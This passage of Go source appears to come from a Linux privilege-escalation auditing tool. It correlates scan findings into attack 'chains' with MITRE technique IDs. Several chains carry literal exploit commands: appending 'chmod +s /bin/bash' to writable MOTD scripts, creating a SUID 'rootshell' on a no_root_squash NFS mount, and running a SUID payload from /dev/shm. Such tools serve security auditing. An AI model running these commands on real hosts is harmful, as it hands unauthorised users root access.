				Description: fmt.Sprintf("A plaintext credential was identified in '%s'. Account '%s' may share this password across local authentication services.", cand.Source, targetUser),
				Exploit:     fmt.Sprintf("Verify offline or test manually: su - %s", targetUser),
				TargetPath:  cand.Source,
			})

			if len(results) >= 5 {
				return results
			}
		}
	}

	return results
}

// ── CHAIN 36: Shell Script Wildcard Injection ───────────────
type WildcardInjectionChain struct{}

func (c *WildcardInjectionChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Wildcards {
		if !w.IsDangerous {
			continue
		}
		risk := "100% CONFIRMED"
		if !w.IsWritableDir {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Wildcard Injection via %s in %s", w.VulnerableCmd, filepath.Base(w.SourceFile)),
			RiskLevel:   risk,
			Description: fmt.Sprintf("%s. Working directory: %s (User writable: %v)", w.Reason, w.WorkingDir, w.IsWritableDir),
			Exploit:     w.ExploitHint,
			TargetPath:  w.WorkingDir,
		})
	}
	return results
}

// ── CHAIN 37: Python Library & Path Hijacking ───────────────
type PythonHijackChain struct{}

func (c *PythonHijackChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ph := range report.PythonHijack {
		if !ph.IsDangerous {
			continue
		}
		risk := "100% CONFIRMED"
		if ph.Type != "Writable Script Directory" {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Python Library Hijacking: %s (%s)", ph.Type, filepath.Base(ph.Path)),
			RiskLevel:   risk,
			Description: ph.Reason,
			Exploit:     ph.ExploitHint,
			TargetPath:  ph.Path,
		})
	}
	return results
}

// ── CHAIN 38: Sudoers.d Drop-In Writability ─────────────────
type SudoersDropinChain struct{}

func (c *SudoersDropinChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, s := range report.SudoersDropin {
		risk := "100% CONFIRMED"
		if !s.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Sudoers Drop-In Rule Injection: %s", filepath.Base(s.Path)),
			RiskLevel:   risk,
			Description: s.Reason,
			Exploit:     s.ExploitHint,
			TargetPath:  s.Path,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548.003",
		})
	}
	return results
}

// ── CHAIN 39: Root Shell RC Poisoning ───────────────────────
type ShellRCPoisonChain struct{}

func (c *ShellRCPoisonChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, rc := range report.ShellRC {
		risk := "100% CONFIRMED"
		if rc.RiskLevel != "CRITICAL" {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Root Shell Initialization Poisoning: %s", filepath.Base(rc.Path)),
			RiskLevel:   risk,
			Description: rc.Reason,
			Exploit:     rc.ExploitHint,
			TargetPath:  rc.Path,
			TriggerType: "🔑 ON-LOGIN",
			MitreID:     "T1546.004",
		})
	}
	return results
}

// ── CHAIN 40: at Daemon Job Injection ───────────────────────
type AtJobRootChain struct{}

func (c *AtJobRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, at := range report.AtJobs {
		risk := "100% CONFIRMED"
		if !at.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("at Daemon Scheduled Job Injection: %s", filepath.Base(at.Path)),
			RiskLevel:   risk,
			Description: at.Reason,
			Exploit:     at.ExploitHint,
			TargetPath:  at.Path,
			TriggerType: "⏰ SCHEDULED",
			MitreID:     "T1053.002",
		})
	}
	return results
}

// ── CHAIN 41: Fstab User-Mount & Hardening ──────────────────
type FstabMountChain struct{}

func (c *FstabMountChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, fs := range report.Fstab {
		risk := "POTENTIAL"
		if fs.IsDangerous {
			risk = "POTENTIAL - SUID PAYLOAD DELIVERY"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Insecure Mount Configuration: %s (%s)", fs.MountPoint, fs.FSType),
			RiskLevel:   risk,
			Description: fs.Reason,
			Exploit:     fs.ExploitHint,
			TargetPath:  fs.MountPoint,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548",
		})
	}
	return results
}

// ── CHAIN 42: Snap/Flatpak SUID Helper Escape ───────────────
type SnapEscapeChain struct{}

func (c *SnapEscapeChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, snap := range report.SnapAudit {
		risk := "100% CONFIRMED"
		if !snap.IsDangerous {
			risk = "POTENTIAL"
		}
		name := fmt.Sprintf("Snap Confinement Bypass: %s", snap.Binary)
		if snap.CVE != "" {
			if snap.IsDangerous {
				name = fmt.Sprintf("Snapd SUID Privilege Escalation: %s (%s)", snap.Binary, snap.CVE)
			} else {
				name = fmt.Sprintf("Flatpak Portal Sandbox Escape: %s (%s)", snap.Binary, snap.CVE)
			}
		}
		results = append(results, ChainResult{
			Name:        name,
			RiskLevel:   risk,
			Description: snap.Reason,
			Exploit:     snap.ExploitHint,
			TargetPath:  snap.Path,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548.001",
		})
	}
	return results
}

// ── CHAIN 43: Git Hook Injection in Shared Repos ────────────
type GitHookRootChain struct{}

func (c *GitHookRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, gh := range report.GitHooks {
		risk := "100% CONFIRMED"
		if !gh.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Shared Git Hook Injection: %s (%s)", filepath.Base(gh.RepoPath), gh.HookName),
			RiskLevel:   risk,
			Description: gh.Reason,
			Exploit:     gh.ExploitHint,
			TargetPath:  gh.HookPath,
			TriggerType: "🔑 ON-LOGIN",
			MitreID:     "T1546",
		})
	}
	return results
}

// ── CHAIN 44: Xinetd Service Configuration Hijack ───────────
type XinetdRootChain struct{}

func (c *XinetdRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, x := range report.Xinetd {
		risk := "100% CONFIRMED"
		if !x.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Xinetd Service Configuration Hijack: %s", x.ServiceName),
			RiskLevel:   risk,
			Description: x.Reason,
			Exploit:     x.ExploitHint,
			TargetPath:  x.ConfigFile,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1543.002",
		})
	}
	return results
}

// ── CHAIN 45: MOTD / Profile.d Login Execution ──────────────
type MotdProfiledChain struct{}

func (c *MotdProfiledChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if strings.Contains(w.Type, "update-motd.d") {
			exploit := fmt.Sprintf("echo 'chmod +s /bin/bash' >> %s", w.Path)
			if strings.Contains(w.Type, "Directory") {
				exploit = fmt.Sprintf("echo -e '#!/bin/sh\\nchmod +s /bin/bash' > %s/99-pwn && chmod +x %s/99-pwn", w.Path, w.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable MOTD Script Execution on Login: %s", filepath.Base(w.Path)),
				RiskLevel:   "100% CONFIRMED",
				Description: fmt.Sprintf("Script '%s' executes with root privileges whenever an administrator logs in via SSH or console.", w.Path),
				Exploit:     exploit,
				TargetPath:  w.Path,
				TriggerType: "🔑 ON-LOGIN",
				MitreID:     "T1546.004",
			})
		} else if strings.Contains(w.Type, "profile.d") {
			exploit := fmt.Sprintf("echo 'echo \"[!] compromised\"' >> %s", w.Path)
			if strings.Contains(w.Type, "Directory") {
				exploit = fmt.Sprintf("echo -e '#!/bin/sh\\necho \"[!] compromised\"' > %s/99-pwn.sh && chmod +x %s/99-pwn.sh", w.Path, w.Path)
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable Profile.d Script Execution on Login: %s", filepath.Base(w.Path)),
				RiskLevel:   "POTENTIAL",
				Description: fmt.Sprintf("Script '%s' is sourced by all interactive login shells. Modifying this script executes code under the context of any logging-in user (including root).", w.Path),
				Exploit:     exploit,
				TargetPath:  w.Path,
				TriggerType: "🔑 ON-LOGIN",
				MitreID:     "T1546.004",
			})
		}
	}
	return results
}

// ── CHAIN 46: Active Sudo Token & TTY Injection Hijack ──────
type SudoTokenTTYChain struct{}

func (c *SudoTokenTTYChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, st := range report.SudoTokens {
		if !st.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Sudo Token / TTY Hijacking: %s", st.Vector),
			RiskLevel:   "100% CONFIRMED",
			Description: st.Reason,
			Exploit:     st.ExploitHint,
			TargetPath:  st.Path,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548.003",
		})
	}
	return results
}

// ── CHAIN 47: Unprivileged User Namespace Kernel LPE Prerequisite ──
type SysctlKernelExploitChain struct{}

func (c *SysctlKernelExploitChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	hasUserNS := false
	for _, sc := range report.SysctlResults {
		if sc.Key == "kernel.unprivileged_userns_clone" && sc.CurrentValue == "1" {
			hasUserNS = true
			break
		}
	}
	if !hasUserNS {
		for _, sub := range report.SubUIDResults {
			if sub.IsDangerous && (sub.Type == "userns_unprivileged_enabled" || sub.Type == "sysctl") {
				hasUserNS = true
				break
			}
		}
	}
	if !hasUserNS {
		return results
	}

	for _, vInfo := range report.Vulnerabilities {
		if !vInfo.IsDangerous {
			continue
		}
		for _, vul := range vInfo.Vulnerabilities {
			lower := strings.ToLower(vul.Name + " " + vul.Description + " " + vul.CVE)
			if strings.Contains(lower, "namespace") || strings.Contains(lower, "overlayfs") || strings.Contains(lower, "gameover") || strings.Contains(lower, "dirty cred") || strings.Contains(lower, "cve-2022-25636") || strings.Contains(lower, "cve-2023-0386") {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("Kernel Namespace LPE Actionable: %s (%s)", vul.CVE, vul.Name),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("Kernel vulnerability %s is verified actionable because kernel.unprivileged_userns_clone=1 permits unprivileged namespace creation required for exploitation.", vul.CVE),
					Exploit:     vul.ExploitHint,
					TriggerType: "⚡ INSTANT",
					MitreID:     "T1068",
				})
			}
		}
	}
	return results
}

// ── CHAIN 48: SubUID / SubGID User Namespace Mapping ────────
type SubUIDNamespaceChain struct{}

func (c *SubUIDNamespaceChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, sub := range report.SubUIDResults {
		if sub.IsDangerous && (sub.Type == "userns_unprivileged_enabled" || sub.Type == "sysctl" || strings.Contains(sub.Type, "subuid") || strings.Contains(sub.Type, "subgid")) {
			name := "Unprivileged User Namespace Clone Enabled"
			if strings.Contains(sub.Type, "subuid") || strings.Contains(sub.Type, "subgid") {
				name = fmt.Sprintf("SubUID/SubGID User Namespace Mapping: %s", sub.TargetUser)
			}
			exploit := sub.ExploitHint
			if exploit == "" {
				exploit = "unshare -U -m -r"
			}
			results = append(results, ChainResult{
				Name:        name,
				RiskLevel:   "POTENTIAL",
				Description: sub.Reason,
				Exploit:     exploit,
				TriggerType: "⚡ INSTANT",
				MitreID:     "T1068",
			})
		}
	}
	return results
}

// ── CHAIN 49: NFS No-Root-Squash Local Mount Correlation ────
type NfsLocalMountChain struct{}

func (c *NfsLocalMountChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, nfs := range report.NFSExports {
		if !nfs.HasNoRootSquash {
			continue
		}
		for _, fs := range report.Fstab {
			if strings.Contains(fs.FSType, "nfs") && (fs.Device == nfs.Path || strings.HasSuffix(fs.Device, nfs.Path)) {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("NFS no_root_squash Export Locally Mounted: %s -> %s", nfs.Path, fs.MountPoint),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("NFS export '%s' (no_root_squash) is mounted locally at '%s'. Remote mount is not required — unprivileged users can deploy SUID binaries via local mount if permissions permit.", nfs.Path, fs.MountPoint),
					Exploit:     fmt.Sprintf("cp /bin/bash %s/rootshell && chmod +s %s/rootshell", fs.MountPoint, fs.MountPoint),
					TargetPath:  fs.MountPoint,
					TriggerType: "⚡ INSTANT",
					MitreID:     "T1136.001",
				})
			}
		}
	}
	return results
}

// ── CHAIN 50: Insecure Shared Memory / Tempfs SUID Delivery ─
type ShmSuidDeliveryChain struct{}

func (c *ShmSuidDeliveryChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, m := range report.MountResults {
		if m.IsDangerous && m.MountPoint == "/dev/shm" && strings.Contains(m.MissingFlag, "nosuid") {
			results = append(results, ChainResult{
				Name:        "Insecure Shared Memory Partition Allows SUID Execution: /dev/shm",
				RiskLevel:   "POTENTIAL",
				Description: "The /dev/shm shared memory partition is mounted without 'nosuid' and is world-writable by default. Any SUID binary written or linked here will execute with elevated privileges.",
				Exploit:     "cp /tmp/suid_payload /dev/shm/payload && /dev/shm/payload",
				TargetPath:  m.MountPoint,
				TriggerType: "⚡ INSTANT",
				MitreID:     "T1548.001",
			})
		}
	}
	return results
}

// ── CHAIN 51: systemd-tmpfiles drop-in or directive hijacking ──────────────
type TmpfilesDropinChain struct{}

func (c *TmpfilesDropinChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, tf := range report.TmpfilesD {
		if !tf.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("systemd-tmpfiles Privilege Escalation (%s)", tf.Type),
			Description: tf.Reason,
			RiskLevel:   tf.RiskLevel,
			Exploit:     tf.ExploitHint,
			TargetPath:  tf.Path,
			TriggerType: "⏰ SCHEDULED",
			MitreID:     "T1543.002",
		})
	}
	return results
}
